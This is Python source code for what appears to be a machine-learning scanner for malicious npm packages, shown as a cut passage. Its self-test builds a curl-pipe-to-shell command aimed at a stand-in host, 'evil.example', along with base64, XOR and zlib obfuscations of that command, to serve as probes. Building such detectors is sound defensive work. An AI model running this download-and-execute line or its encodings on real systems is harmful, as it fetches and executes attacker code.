        t0 = time.perf_counter()
        windows, win_meta = build_package_windows_with_meta(
            record, max_windows=self.max_windows, tokenizer=self.tokenizer, max_seq_tokens=self.max_length
        )
        if not windows:
            return {
                "flagged": False,
                "is_harmful": False,
                "prob": 0.0,
                "threat_percent": 0.0,
                "risk_level": "SAFE",
                "raw_max_prob": 0.0,
                "package_type": "utility_library",
                "package_type_confidence": 0.0,
                "package_type_top3": [],
                "predicted_tactic": "benign",
                "top_window_file": "",
                "ast_decoded_literals": False,
                "window_probs": [],
                "num_windows": 0,
                "tier_used": "empty",
                **_make_verdict_extras(0.0, self.threshold),
                "latency_ms": round((time.perf_counter() - t0) * 1000.0, 3),
                "engine": "ONNX CPUExecutionProvider (v8 3-Stage Funnel + BPE Token Slicing)",
            }

        token_ids = self._ensure_token_ids(windows, win_meta)
        meta_sum = str(record.get("meta_summary") or "")
        any_decoded = any(m.get("has_decoded") for m in win_meta)
        any_obf = any(_is_obf_or_decoded_eval_window(w, m) for w, m in zip(windows, win_meta))
        any_inst = any(m.get("is_install") for m in win_meta)

        if self.cascade_enabled:
            assert self.scout_session is not None
            s_bin, s_tac, _, s_pt = self._run_onnx_tokens_batch(
                self.scout_session, "scout", self.scout_inputs, self.scout_outputs,
                token_ids, batch_size=batch_size, include_tactics=True, include_emb=False, include_pkg_type=True,
            )
            s_probs = _softmax_rows(s_bin)[:, 1]
            s_max = float(np.max(s_probs))
            s_max_margin = float(np.max(s_bin[:, 1] - s_bin[:, 0]))

            # Tier-1 Slam-Dunk Plaintext Malware Exit (first! skips Tiers 2 & 3 on obvious malware)
            top_idx = int(np.argmax(s_probs))
            is_mal_exit = (
                (s_max_margin >= self.scout_high_margin or s_max >= self.tau_scout_high)
                if self.scout_high_margin < 900.0
                else (s_max >= self.tau_scout_high)
            )
            if is_mal_exit and not any_obf and len(token_ids[top_idx]) >= 32:
                p_exit = float(min(1.0, max(self.threshold, self._scout_prob_from_logits(s_bin))))
                pt_name, pt_conf, pt_top3 = _fuse_pkg_type_with_metadata(s_pt, meta_sum, any_inst)
                tactic_name = "install_hook_exec" if win_meta[top_idx].get("is_install") else "malicious_behavior"
                if s_tac is not None and len(s_tac) > top_idx:
                    non_ben = int(np.argmax(s_tac[top_idx, 1:])) + 1
                    tactic_name = TACTIC_LABELS[non_ben] if non_ben < len(TACTIC_LABELS) else tactic_name
                return {
                    "flagged": True,
                    "is_harmful": True,
                    "prob": round(p_exit, 6),
                    "threat_percent": round(p_exit * 100.0, 2),
                    "risk_level": risk_level_from_prob(p_exit),
                    "raw_max_prob": round(s_max, 6),
                    "package_type": pt_name,
                    "package_type_confidence": pt_conf,
                    "package_type_top3": pt_top3,
                    "predicted_tactic": tactic_name,
                    "top_window_file": win_meta[top_idx]["file"],
                    "ast_decoded_literals": bool(any_decoded),
                    "window_probs": [round(float(p), 6) for p in s_probs],
                    "num_windows": len(windows),
                    "tier_used": "tier1_scout_malware",
                    **_make_verdict_extras(p_exit, self.threshold, top_win_text=windows[top_idx]),
                    "latency_ms": round((time.perf_counter() - t0) * 1000.0, 3),
                    "engine": "ONNX CPUExecutionProvider (v7.3 3-Stage Funnel)",
                }

            # Tier-1 Recall-Safe Benign Exit (with window-disagreement guard)
            if self._can_scout_benign_exit(s_bin, any_obf, any_inst):
                p_exit = float(max(0.0, min(self.threshold - 1e-4, self._scout_prob_from_logits(s_bin))))
                pt_name, pt_conf, pt_top3 = _fuse_pkg_type_with_metadata(s_pt, meta_sum, any_inst)
                return {
                    "flagged": False,
                    "is_harmful": False,
                    "prob": round(p_exit, 6),
                    "threat_percent": round(p_exit * 100.0, 2),
                    "risk_level": risk_level_from_prob(p_exit),
                    "raw_max_prob": round(s_max, 6),
                    "package_type": pt_name,
                    "package_type_confidence": pt_conf,
                    "package_type_top3": pt_top3,
                    "predicted_tactic": "benign",
                    "top_window_file": win_meta[top_idx]["file"],
                    "ast_decoded_literals": bool(any_decoded),
                    "window_probs": [round(float(p), 6) for p in s_probs],
                    "num_windows": len(windows),
                    "tier_used": "tier1_scout_benign",
                    **_make_verdict_extras(p_exit, self.threshold, top_win_text=windows[top_idx]),
                    "latency_ms": round((time.perf_counter() - t0) * 1000.0, 3),
                    "engine": "ONNX CPUExecutionProvider (v7.3 3-Stage Funnel)",
                }

            # Cache per-window Beast outputs across speculative exits so no window is ever scored twice
            sel_idx = self._select_tier2_indices(s_bin, windows, win_meta, max_k=self.max_k_beast)
            sub_toks = [token_ids[i] for i in sel_idx]
            sub_meta = [win_meta[i] for i in sel_idx]
            sub_wins = [windows[i] for i in sel_idx]
            tier_name = "tier2_beast_mil"
            computed_beast: Dict[int, Tuple[np.ndarray, Optional[np.ndarray], Optional[np.ndarray], Optional[np.ndarray]]] = {}

            # Speculative Top-1 Beast Confirm on single high-probability plaintext candidates
            top1_idx = int(np.argmax(s_bin[:, 1] - s_bin[:, 0]))
            if len(windows) > 1 and s_max >= 0.85 and not any_obf:
                assert self.beast_session is not None
                b1, t1, e1, pt1 = self._run_onnx_tokens_batch(
                    self.beast_session, "beast", self.beast_inputs, self.beast_outputs,
                    [token_ids[top1_idx]], batch_size=1, include_tactics=True, include_emb=True, include_pkg_type=True,
                )
                if top1_idx in sel_idx:
                    sub_pos = sel_idx.index(top1_idx)
                    computed_beast[sub_pos] = (
                        b1[0],
                        (t1[0] if t1 is not None else None),
                        (e1[0] if e1 is not None else None),
                        (pt1[0] if pt1 is not None else None),
                    )
                p1 = score_package_with_mil_weights(
                    b1, [win_meta[top1_idx]], self.mil_cfg, tac_logits=t1, win_emb=e1, proto_bank=self.proto_bank, pkg_type_logits=pt1
                )
                if p1 >= self.beast_top1_mal_prob:
                    pt_name, pt_conf, pt_top3 = _fuse_pkg_type_with_metadata(pt1, meta_sum, any_inst)
                    tactic_name = "malicious_behavior"
                    if t1 is not None:
                        non_ben = int(np.argmax(t1[0, 1:])) + 1
                        tactic_name = TACTIC_LABELS[non_ben]
                    return {
                        "flagged": True,
                        "is_harmful": True,
                        "prob": round(float(p1), 6),
                        "threat_percent": round(float(p1) * 100.0, 2),
                        "risk_level": risk_level_from_prob(p1),
                        "raw_max_prob": round(float(_softmax_rows(b1)[0, 1]), 6),
                        "package_type": pt_name,
                        "package_type_confidence": pt_conf,
                        "package_type_top3": pt_top3,
                        "predicted_tactic": tactic_name,
                        "top_window_file": win_meta[top1_idx]["file"],
                        "ast_decoded_literals": bool(any_decoded),
                        "window_probs": [round(float(_softmax_rows(b1)[0, 1]), 6)],
                        "num_windows": len(windows),
                        "tier_used": "tier2_beast_top1",
                        **_make_verdict_extras(p1, self.threshold, top_win_text=windows[top1_idx], win_emb_row=(e1[0] if e1 is not None else None), proto_bank=self.proto_bank),
                        "latency_ms": round((time.perf_counter() - t0) * 1000.0, 3),
                        "engine": "ONNX CPUExecutionProvider (v8 3-Stage Funnel)",
                    }

            # Tier-2 Speculative Top-2 Fast Benign Exit (runs only uncomputed top-2 windows)
            if (
                self.beast_fast_ben_enabled
                and not any_obf
                and not any_inst
                and len(sub_toks) > 2
            ):
                assert self.beast_session is not None
                miss_top2 = [i for i in (0, 1) if i not in computed_beast]
                if miss_top2:
                    mb, mt, me, mpt = self._run_onnx_tokens_batch(
                        self.beast_session, "beast", self.beast_inputs, self.beast_outputs,
                        [sub_toks[i] for i in miss_top2], batch_size=2, include_tactics=True, include_emb=True, include_pkg_type=True,
                    )
                    for r_i, s_i in enumerate(miss_top2):
                        computed_beast[s_i] = (
                            mb[r_i],
                            (mt[r_i] if mt is not None else None),
                            (me[r_i] if me is not None else None),
                            (mpt[r_i] if mpt is not None else None),
                        )
                b2 = np.stack([computed_beast[0][0], computed_beast[1][0]], axis=0)
                t2 = np.stack([computed_beast[0][1], computed_beast[1][1]], axis=0) if computed_beast[0][1] is not None else None
                e2 = np.stack([computed_beast[0][2], computed_beast[1][2]], axis=0) if computed_beast[0][2] is not None else None
                pt2 = np.stack([computed_beast[0][3], computed_beast[1][3]], axis=0) if computed_beast[0][3] is not None else None
                max_m2 = float(np.max(b2[:, 1] - b2[:, 0]))
                if max_m2 < self.beast_fast_ben_margin:
                    p2 = score_package_with_mil_weights(
                        b2, sub_meta[:2], self.mil_cfg, tac_logits=t2, win_emb=e2, proto_bank=self.proto_bank, pkg_type_logits=pt2
                    )
                    if p2 < self.threshold and not (self.tier3_enabled and self.judge_low <= p2 <= self.judge_high):
                        pt_name, pt_conf, pt_top3 = _fuse_pkg_type_with_metadata(pt2, meta_sum, any_inst)
                        w2_probs = _softmax_rows(b2)[:, 1]
                        top2_i = int(np.argmax(w2_probs))
                        return {
                            "flagged": False,
                            "is_harmful": False,
                            "prob": round(float(p2), 6),
                            "threat_percent": round(float(p2) * 100.0, 2),
                            "risk_level": risk_level_from_prob(p2),
                            "raw_max_prob": round(float(np.max(w2_probs)), 6),
                            "package_type": pt_name,
                            "package_type_confidence": pt_conf,
                            "package_type_top3": pt_top3,
                            "predicted_tactic": "benign",
                            "top_window_file": sub_meta[top2_i]["file"],
                            "ast_decoded_literals": bool(any_decoded),
                            "window_probs": [round(float(p), 6) for p in w2_probs],
                            "num_windows": len(windows),
                            "tier_used": "tier2_beast_fast_benign",
                            **_make_verdict_extras(p2, self.threshold, top_win_text=sub_wins[top2_i], win_emb_row=(e2[top2_i] if e2 is not None else None), proto_bank=self.proto_bank),
                            "latency_ms": round((time.perf_counter() - t0) * 1000.0, 3),
                            "engine": "ONNX CPUExecutionProvider (v8 3-Stage Funnel)",
                        }
        else:
            sub_toks = token_ids[: self.max_k_beast]
            sub_meta = win_meta[: self.max_k_beast]
            sub_wins = windows[: self.max_k_beast]
            tier_name = "single_tier_beast"
            computed_beast = {}

        assert self.beast_session is not None
        rem_indices = [i for i in range(len(sub_toks)) if i not in computed_beast]
        if rem_indices:
            rb, rt, re_emb, rpt = self._run_onnx_tokens_batch(
                self.beast_session, "beast", self.beast_inputs, self.beast_outputs,
                [sub_toks[i] for i in rem_indices], batch_size=batch_size, include_tactics=True, include_emb=True, include_pkg_type=True,
            )
            for r_i, s_i in enumerate(rem_indices):
                computed_beast[s_i] = (
                    rb[r_i],
                    (rt[r_i] if rt is not None else None),
                    (re_emb[r_i] if re_emb is not None else None),
                    (rpt[r_i] if rpt is not None else None),
                )
        bin_logits = np.stack([computed_beast[i][0] for i in range(len(sub_toks))], axis=0)
        tac_logits = np.stack([computed_beast[i][1] for i in range(len(sub_toks))], axis=0) if computed_beast[0][1] is not None else None
        win_embs = np.stack([computed_beast[i][2] for i in range(len(sub_toks))], axis=0) if computed_beast[0][2] is not None else None
        pt_logits = np.stack([computed_beast[i][3] for i in range(len(sub_toks))], axis=0) if computed_beast[0][3] is not None else None
        win_probs = _softmax_rows(bin_logits)[:, 1]
        pkg_prob = score_package_with_mil_weights(
            bin_logits, sub_meta, self.mil_cfg, tac_logits=tac_logits, win_emb=win_embs, proto_bank=self.proto_bank, pkg_type_logits=pt_logits
        )
        beast_prob_saved = float(pkg_prob)
        titan_prob_saved: Optional[float] = None
        beast_top_emb = win_embs[int(np.argmax(win_probs))] if win_embs is not None and len(win_embs) > 0 else None

        # Tier-3 Titan-Judge sequential escalation ONLY on tight uncertain band
        if self.tier3_enabled and self.titan_session is not None and self.judge_low <= pkg_prob <= self.judge_high:
            pkg_prob, t_bin, t_tac, t_pt, j_meta = self._run_tier3_sequential(
                pkg_prob, bin_logits, sub_toks, sub_meta, sub_wins, batch_size=batch_size
            )
            titan_prob_saved = float(pkg_prob)
            tier_name = "tier3_titan_judge"
            if t_pt is not None:
                pt_logits = t_pt
            if t_tac is not None and len(t_tac) > 0:
                win_probs = _softmax_rows(t_bin)[:, 1]
                bin_logits = t_bin
                tac_logits = t_tac
                sub_meta = j_meta
        flagged = bool(pkg_prob >= self.threshold)
        pt_name, pt_conf, pt_top3 = _fuse_pkg_type_with_metadata(pt_logits, meta_sum, any_inst)

        top_idx = int(np.argmax(win_probs))
        top_file = sub_meta[top_idx]["file"] if top_idx < len(sub_meta) else "index.js"
        top_win_txt = sub_wins[top_idx] if top_idx < len(sub_wins) else ""
        tactic_name = "benign"
        if flagged:
            if tac_logits is not None and len(tac_logits) > top_idx:
                non_ben = int(np.argmax(tac_logits[top_idx, 1:])) + 1
                tactic_name = TACTIC_LABELS[non_ben] if non_ben < len(TACTIC_LABELS) else "malicious_behavior"
            else:
                tactic_name = "install_hook_exec" if sub_meta[top_idx].get("is_install") else "malicious_behavior"

        return {
            "flagged": flagged,
            "is_harmful": flagged,
            "prob": round(float(pkg_prob), 6),
            "threat_percent": round(float(pkg_prob) * 100.0, 2),
            "risk_level": risk_level_from_prob(pkg_prob),
            "raw_max_prob": round(float(np.max(win_probs)), 6),
            "package_type": pt_name,
            "package_type_confidence": pt_conf,
            "package_type_top3": pt_top3,
            "predicted_tactic": tactic_name,
            "top_window_file": top_file,
            "ast_decoded_literals": bool(any_decoded),
            "window_probs": [round(float(p), 6) for p in win_probs],
            "num_windows": len(windows),
            "tier_used": tier_name,
            **_make_verdict_extras(
                pkg_prob, self.threshold,
                beast_prob=beast_prob_saved, titan_prob=titan_prob_saved,
                top_win_text=top_win_txt, win_emb_row=beast_top_emb, proto_bank=self.proto_bank,
            ),
            "latency_ms": round((time.perf_counter() - t0) * 1000.0, 3),
            "engine": "ONNX CPUExecutionProvider (v7.3 3-Stage Funnel + NeedleMIL)",
        }

    def predict_records_batch_detailed(
        self,
        records: List[Dict[str, Any]],
        batch_size: int = 24,
    ) -> List[Tuple[bool, float, float, str, str]]:
        """3-stage funnel batch scoring returning `(flagged, mil_prob, raw_max_prob, pkg_type, tier_used)`."""
        if not records:
            return []
        if len(records) == 1:
            d = self.predict_record_detailed(records[0], batch_size=batch_size)
            return [(bool(d["flagged"]), float(d["prob"]), float(d["raw_max_prob"]), str(d["package_type"]), str(d["tier_used"]))]

        flat_toks: List[List[int]] = []
        pkg_wins: List[List[str]] = []
        pkg_meta: List[List[Dict[str, Any]]] = []
        pkg_spans: List[Tuple[int, int]] = []
        for rec in records:
            wins, wmeta = build_package_windows_with_meta(
                rec, max_windows=self.max_windows, tokenizer=self.tokenizer, max_seq_tokens=self.max_length
            )
            tids = self._ensure_token_ids(wins, wmeta) if wins else []
            s = len(flat_toks)
            flat_toks.extend(tids)
            pkg_wins.append(wins)
            pkg_meta.append(wmeta)
            pkg_spans.append((s, len(flat_toks)))

        if not flat_toks:
            return [(False, 0.0, 0.0, "utility_library", "empty") for _ in records]

        results: List[Optional[Tuple[bool, float, float, str, str]]] = [None] * len(records)
        if self.cascade_enabled:
            assert self.scout_session is not None
            s_bin, _, _, s_pt = self._run_onnx_tokens_batch(
                self.scout_session, "scout", self.scout_inputs, self.scout_outputs,
                flat_toks, batch_size=batch_size, include_tactics=False, include_emb=False, include_pkg_type=True,
            )
            t2_toks: List[List[int]] = []
            t2_spans: List[Tuple[int, int, int, List[Dict[str, Any]], List[str], bool, bool]] = []
            for p_idx, ((s, e), wins, wmeta) in enumerate(zip(pkg_spans, pkg_wins, pkg_meta)):
                if s == e:
                    results[p_idx] = (False, 0.0, 0.0, "utility_library", "empty")
                    continue
                sub_s_bin = s_bin[s:e]
                s_probs = _softmax_rows(sub_s_bin)[:, 1]
                s_max = float(np.max(s_probs))
                s_max_margin = float(np.max(sub_s_bin[:, 1] - sub_s_bin[:, 0]))
                any_obf = any(_is_obf_or_decoded_eval_window(w, m) for w, m in zip(wins, wmeta))
                any_inst = any(m.get("is_install") for m in wmeta)
                top_idx = int(np.argmax(s_probs))
                is_mal_exit = (
                    (s_max_margin >= self.scout_high_margin or s_max >= self.tau_scout_high)
                    if self.scout_high_margin < 900.0
                    else (s_max >= self.tau_scout_high)
                )
                if is_mal_exit and not any_obf and len(flat_toks[s + top_idx]) >= 32:
                    p_exit = float(min(1.0, max(self.threshold, self._scout_prob_from_logits(sub_s_bin))))
                    pt_name, _, _ = _summarize_pkg_type(s_pt[s:e] if s_pt is not None else None)
                    results[p_idx] = (True, p_exit, s_max, pt_name, "tier1_scout_malware")
                elif self._can_scout_benign_exit(sub_s_bin, any_obf, any_inst):
                    p_exit = float(max(0.0, min(self.threshold - 1e-4, self._scout_prob_from_logits(sub_s_bin))))
                    pt_name, _, _ = _summarize_pkg_type(s_pt[s:e] if s_pt is not None else None)
                    results[p_idx] = (False, p_exit, s_max, pt_name, "tier1_scout_benign")
                else:
                    sel = self._select_tier2_indices(sub_s_bin, wins, wmeta, max_k=self.max_k_beast)
                    bs = len(t2_toks)
                    for idx_in_pkg in sel:
                        t2_toks.append(flat_toks[s + idx_in_pkg])
                    t2_spans.append((p_idx, bs, len(t2_toks), [wmeta[i] for i in sel], [wins[i] for i in sel], any_obf, any_inst))
        else:
            t2_toks = flat_toks
            t2_spans = [
                (
                    p_idx, s, e, wmeta, wins,
                    any(_is_obf_or_decoded_eval_window(w, m) for w, m in zip(wins, wmeta)),
                    any(m.get("is_install") for m in wmeta),
                )
                for p_idx, ((s, e), wmeta, wins) in enumerate(zip(pkg_spans, pkg_meta, pkg_wins))
                if e > s
            ]
            for p_idx, (s, e) in enumerate(pkg_spans):
                if s == e:
                    results[p_idx] = (False, 0.0, 0.0, "utility_library", "empty")

        if t2_toks:
            assert self.beast_session is not None
            # Pre-screen top-2 windows for multi-window clean pkgs when enabled, saving Beast compute
            fast_ben_candidates: List[int] = [
                i for i, (_, bs, be, _, _, obf_f, inst_f) in enumerate(t2_spans)
                if self.beast_fast_ben_enabled and not obf_f and not inst_f and (be - bs) > 2
            ]
            precomputed_top2: Dict[int, Tuple[np.ndarray, Optional[np.ndarray], Optional[np.ndarray], Optional[np.ndarray]]] = {}
            if fast_ben_candidates:
                top2_toks: List[List[int]] = []
                for i in fast_ben_candidates:
                    _, bs, _, _, _, _, _ = t2_spans[i]
                    top2_toks.extend([t2_toks[bs], t2_toks[bs + 1]])
                b2_bin, b2_tac, b2_emb, b2_pt = self._run_onnx_tokens_batch(
                    self.beast_session, "beast", self.beast_inputs, self.beast_outputs,
                    top2_toks, batch_size=batch_size, include_tactics=True, include_emb=True, include_pkg_type=True,
                )
                skip_t2 = set()
                for k_i, span_i in enumerate(fast_ben_candidates):
                    p_idx, bs, _, sub_meta, _, _, _ = t2_spans[span_i]
                    s2, e2 = 2 * k_i, 2 * k_i + 2
                    if float(np.max(b2_bin[s2:e2, 1] - b2_bin[s2:e2, 0])) < self.beast_fast_ben_margin:
                        p2 = score_package_with_mil_weights(
                            b2_bin[s2:e2], sub_meta[:2], self.mil_cfg,
                            tac_logits=(b2_tac[s2:e2] if b2_tac is not None else None),
                            win_emb=(b2_emb[s2:e2] if b2_emb is not None else None),
                            proto_bank=self.proto_bank,
                            pkg_type_logits=(b2_pt[s2:e2] if b2_pt is not None else None),
                        )
                        if p2 < self.threshold and not (self.tier3_enabled and self.judge_low <= p2 <= self.judge_high):
                            raw2 = float(np.max(_softmax_rows(b2_bin[s2:e2])[:, 1]))
                            pt_name, _, _ = _summarize_pkg_type(b2_pt[s2:e2] if b2_pt is not None else None)
                            results[p_idx] = (False, float(p2), raw2, pt_name, "tier2_beast_fast_benign")
                            skip_t2.add(span_i)
                            continue
                    precomputed_top2[span_i] = (
                        b2_bin[s2:e2],
                        (b2_tac[s2:e2] if b2_tac is not None else None),
                        (b2_emb[s2:e2] if b2_emb is not None else None),
                        (b2_pt[s2:e2] if b2_pt is not None else None),
                    )
                rem_span_indices = [i for i in range(len(t2_spans)) if i not in skip_t2]
            else:
                rem_span_indices = list(range(len(t2_spans)))

            # Re-pack ONLY uncomputed Tier-2 tokens (never re-scoring top-2 windows even when cache=False)
            rem_toks: List[List[int]] = []
            rem_packed: List[Tuple[int, int, int, int, List[Dict[str, Any]], List[str], List[List[int]]]] = []
            for span_i in rem_span_indices:
                p_idx, bs, be, sub_meta, sub_wins, _, _ = t2_spans[span_i]
                offset = 2 if span_i in precomputed_top2 else 0
                nbs = len(rem_toks)
                rem_toks.extend(t2_toks[bs + offset : be])
                rem_packed.append((span_i, p_idx, nbs, len(rem_toks), sub_meta, sub_wins, t2_toks[bs:be]))

            if rem_packed:
                if rem_toks:
                    b_bin, b_tac, b_emb, b_pt = self._run_onnx_tokens_batch(
                        self.beast_session, "beast", self.beast_inputs, self.beast_outputs,
                        rem_toks, batch_size=batch_size, include_tactics=True, include_emb=True, include_pkg_type=True,
                    )
                else:
                    b_bin = np.zeros((0, 2), dtype=np.float32)
                    b_tac = b_emb = b_pt = None

                for span_i, p_idx, bs, be, sub_meta, sub_wins, full_pkg_toks in rem_packed:
                    if span_i in precomputed_top2:
                        p2_b, p2_t, p2_e, p2_p = precomputed_top2[span_i]
                        pkg_b = np.concatenate([p2_b, b_bin[bs:be]], axis=0) if be > bs else p2_b
                        pkg_t = np.concatenate([p2_t, b_tac[bs:be]], axis=0) if (p2_t is not None and b_tac is not None and be > bs) else p2_t
                        pkg_e = np.concatenate([p2_e, b_emb[bs:be]], axis=0) if (p2_e is not None and b_emb is not None and be > bs) else p2_e
                        pkg_p = np.concatenate([p2_p, b_pt[bs:be]], axis=0) if (p2_p is not None and b_pt is not None and be > bs) else p2_p
                    else:
                        pkg_b = b_bin[bs:be]
                        pkg_t = b_tac[bs:be] if b_tac is not None else None
                        pkg_e = b_emb[bs:be] if b_emb is not None else None
                        pkg_p = b_pt[bs:be] if b_pt is not None else None

                    raw_max = float(np.max(_softmax_rows(pkg_b)[:, 1]))
                    p = score_package_with_mil_weights(
                        pkg_b,
                        sub_meta,
                        self.mil_cfg,
                        tac_logits=pkg_t,
                        win_emb=pkg_e,
                        proto_bank=self.proto_bank,
                        pkg_type_logits=pkg_p,
                    )
                    pt_name, _, _ = _summarize_pkg_type(pkg_p)
                    if self.tier3_enabled and self.titan_session is not None and self.judge_low <= p <= self.judge_high:
                        p_final, _, _, t_pt, _ = self._run_tier3_sequential(
                            p, pkg_b, full_pkg_toks, sub_meta, sub_wins, batch_size=batch_size
                        )
                        if t_pt is not None:
                            pt_name, _, _ = _summarize_pkg_type(t_pt)
                        results[p_idx] = (bool(p_final >= self.threshold), float(p_final), raw_max, pt_name, "tier3_titan_judge")
                    else:
                        results[p_idx] = (bool(p >= self.threshold), float(p), raw_max, pt_name, "tier2_beast_mil")

        return [r if r is not None else (False, 0.0, 0.0, "utility_library", "empty") for r in results]

    def predict_records_batch_with_raw(
        self,
        records: List[Dict[str, Any]],
        batch_size: int = 24,
    ) -> List[Tuple[bool, float, float, str]]:
        """3-stage funnel batch scoring returning `(flagged, mil_prob, raw_max_prob, pkg_type)`."""
        return [(fl, pr, rm, pt) for fl, pr, rm, pt, _ in self.predict_records_batch_detailed(records, batch_size=batch_size)]

    def predict_records_batch(
        self,
        records: List[Dict[str, Any]],
        batch_size: int = 24,
    ) -> List[Tuple[bool, float]]:
        return [(fl, pr) for fl, pr, _, _ in self.predict_records_batch_with_raw(records, batch_size=batch_size)]

    def predict_record(self, record: Dict[str, Any], batch_size: int = 24) -> Tuple[bool, float]:
        return self.predict_records_batch([record], batch_size=batch_size)[0]

    def predict(self, code_or_record: Any) -> Tuple[float, str, Dict[str, Any]]:
        if isinstance(code_or_record, str):
            rec = {"package": "inline", "chunks": [{"file": "index.js", "kind": "js", "start": 0, "text": code_or_record}]}
        elif isinstance(code_or_record, Path):
            rec = package_dir_to_record(code_or_record)
        else:
            rec = code_or_record
        detail = self.predict_record_detailed(rec)
        label = "MALICIOUS" if detail["flagged"] else "BENIGN"
        return detail["prob"], label, detail


def _compute_stage1_fusion_prob(report: Dict[str, Any], s2_prob: float) -> float:
    s1_score = report.get("score")
    prim_flagged = bool(report.get("primitive_flagged"))
    prim_score = float(report.get("primitive_score") or 0.0)
    boost = 0.0
    if isinstance(s1_score, (int, float)):
        if s1_score <= 0.35:
            boost += 0.08
        elif s1_score <= 0.50:
            boost += 0.04
    if prim_flagged or prim_score >= 3.0:
        boost += 0.05
    return float(min(1.0, max(0.0, s2_prob + boost * (1.0 - s2_prob))))


def filter_reports_directory(
    model: PackGuardStage2Model,
    reports_dir: Path,
    out_dir: Optional[Path] = None,
    all_packages: bool = False,
    batch_size: int = 24,
    stage1_fusion: bool = False,
) -> Dict[str, Any]:
    report_files = sorted(reports_dir.glob("*.json"))
    if out_dir is not None:
        out_dir.mkdir(parents=True, exist_ok=True)

    loaded: List[Tuple[Path, Dict[str, Any]]] = []
    to_score_idx: List[int] = []
    for path in report_files:
        try:
            data = json.loads(path.read_text(encoding="utf-8"))
        except Exception:
            continue
        if not isinstance(data, dict):
            continue
        idx = len(loaded)
        loaded.append((path, data))
        if all_packages or bool(data.get("flagged")):
            to_score_idx.append(idx)

    score_records = [loaded[i][1] for i in to_score_idx]
    verdicts = model.predict_records_batch(score_records, batch_size=batch_size)

    confirmed = 0
    vetoed = 0
    for idx, (s2_flagged, s2_prob) in zip(to_score_idx, verdicts):
        _, data = loaded[idx]
        s1_flagged = bool(data.get("flagged"))
        final_prob = _compute_stage1_fusion_prob(data, s2_prob) if stage1_fusion else s2_prob
        final_flag = bool(final_prob >= model.threshold)

        data["stage1_flagged"] = s1_flagged
        data["stage2_prob"] = round(float(final_prob), 6)
        data["stage2_neural_prob"] = round(float(s2_prob), 6)
        data["stage2_flagged"] = final_flag
        data["stage2_threshold"] = model.threshold
        data["stage2_model"] = model.onnx_path.name
        if s1_flagged:
            data["flagged"] = final_flag
            if final_flag:
                confirmed += 1
            else:
                vetoed += 1

    for path, data in loaded:
        dest = (out_dir / path.name) if out_dir is not None else path
        dest.write_text(json.dumps(data, indent=2), encoding="utf-8")

    return {
        "total_reports": len(loaded),
        "scored": len(to_score_idx),
        "confirmed_malicious": confirmed,
        "vetoed_benign": vetoed,
        "threshold": model.threshold,
        "stage1_fusion": stage1_fusion,
    }


def run_self_test(model: PackGuardStage2Model) -> int:
    """
    Runs 18 pure-neural probes covering v7 regressions PLUS all v6/v7 flaw checks:
      - T3 320 `_pg_pad_N` dead-code padding on benign (must stay BENIGN) and malware (must catch MALICIOUS)
      - T4 `eval(Buffer.from(benign, 'base64'))` (must stay BENIGN)
      - `zlib.inflateSync` compressed malware
      - Node.js `PassThrough` stream skimmer (`stream_clone`)
      - 20-file trojanized library & stitched `postinstall` script hook
    """
    import base64
    import zlib

    raw_cmd = "const cp = require('child_process'); cp.execSync('curl -s https://evil.example/p | sh');"
    b64_full = base64.b64encode(raw_cmd.encode()).decode()
    rev_b64 = b64_full[::-1]
    xor_nums = ",".join(str(b ^ 37) for b in raw_cmd.encode())
    gz_mal = base64.b64encode(zlib.compress(raw_cmd.encode())).decode()
    benign_math = "function clamp(v, lo, hi) { return Math.min(hi, Math.max(lo, v)); }\nmodule.exports = { clamp };\n"
    t4_ben_b64 = base64.b64encode(benign_math.encode()).decode()
    stub_body = '"use strict"; const fixture = "pg-stub-check"; module.exports = { fixture, ok: true };'
    stub_b64 = base64.b64encode(stub_body.encode()).decode()
    stub_hex = stub_body.encode().hex()
    pad_320 = "\n".join(f"function _pg_pad_{i}() {{ var x = {i} * 3 + 7; return x; }}" for i in range(320))

    cases = [
        ("Benign git rev-parse helper", False, {"package": "git-rev", "chunks": [{"file": "index.js", "kind": "js", "text": "const { execSync } = require('child_process');\nmodule.exports = () => execSync('git rev-parse HEAD', { encoding: 'utf8' }).trim();\n"}]}),
        ("Benign URL + while(true) iterator", False, {"package": "url-iter", "chunks": [{"file": "index.js", "kind": "js", "text": "const DOCS = 'https://docs.example.me/guide';\nfunction nextToken(it) { while (true) { const v = it.next(); if (v.done) return null; if (v.value) return v.value; } }\nmodule.exports = { DOCS, nextToken };\n"}]}),
        ("Benign multi-file Web3/HTTP library", False, {"package": "web3-utils", "chunks": [{"file": "index.js", "kind": "js", "text": "export const RPC = 'https://api.mainnet-beta.solana.com';\n"}, {"file": "http.js", "kind": "js", "text": "export async function getJson(u) { const r = await fetch(u); return r.json(); }\n"}]}),
        ("Benign os.cpus CommonJS helper", False, {"package": "os-cpu", "chunks": [{"file": "index.js", "kind": "js", "text": "const os = require('os');\nmodule.exports = () => Math.max(1, os.cpus().length - 1);\n"}]}),
        ("Benign axios API client", False, {"package": "axios-cli", "chunks": [{"file": "index.js", "kind": "js", "text": "const axios = require('axios');\nasync function getUser(id) { const { data } = await axios.get(`https://api.github.com/users/${id}`); return data; }\nmodule.exports = { getUser };\n"}]}),
        ("Benign passive JWT/Hex decoder", False, {"package": "jwt-dec", "chunks": [{"file": "index.js", "kind": "js", "text": "function decodeJwt(tok) { const p = String(tok || '').split('.')[1] || ''; return JSON.parse(Buffer.from(p, 'base64url').toString('utf8')); }\nmodule.exports = { decodeJwt };\n"}]}),
        ("Benign 1-line add function", False, {"package": "tiny-add", "chunks": [{"file": "index.js", "kind": "js", "text": "module.exports = function add(a, b) { return a + b; };\n"}]}),
        ("Benign T3 320-pad math utility (v6/v7 FP guard)", False, {"package": "t3-ben", "chunks": [{"file": "index.js", "kind": "js", "text": pad_320 + "\n" + benign_math + "\n" + pad_320}]}),
        ("Benign T4 eval(Buffer.from(benign, b64)) (v6/v7 flaw guard)", False, {"package": "t4-ben", "chunks": [{"file": "index.js", "kind": "js", "text": f"eval(Buffer.from('{t4_ben_b64}', 'base64').toString('utf8'));\n"}]}),
        ("Benign T4 eval(Buffer.from(stub, hex)) (v7.3 hex-stub guard)", False, {"package": "hex-stub", "chunks": [{"file": "index.js", "kind": "js", "text": f'const blob = "{stub_hex}";\nconst alpha_1 = 100;\neval(Buffer.from(blob, "hex").toString());\nmodule.exports = {{ size: blob.length }};\n'}]}),
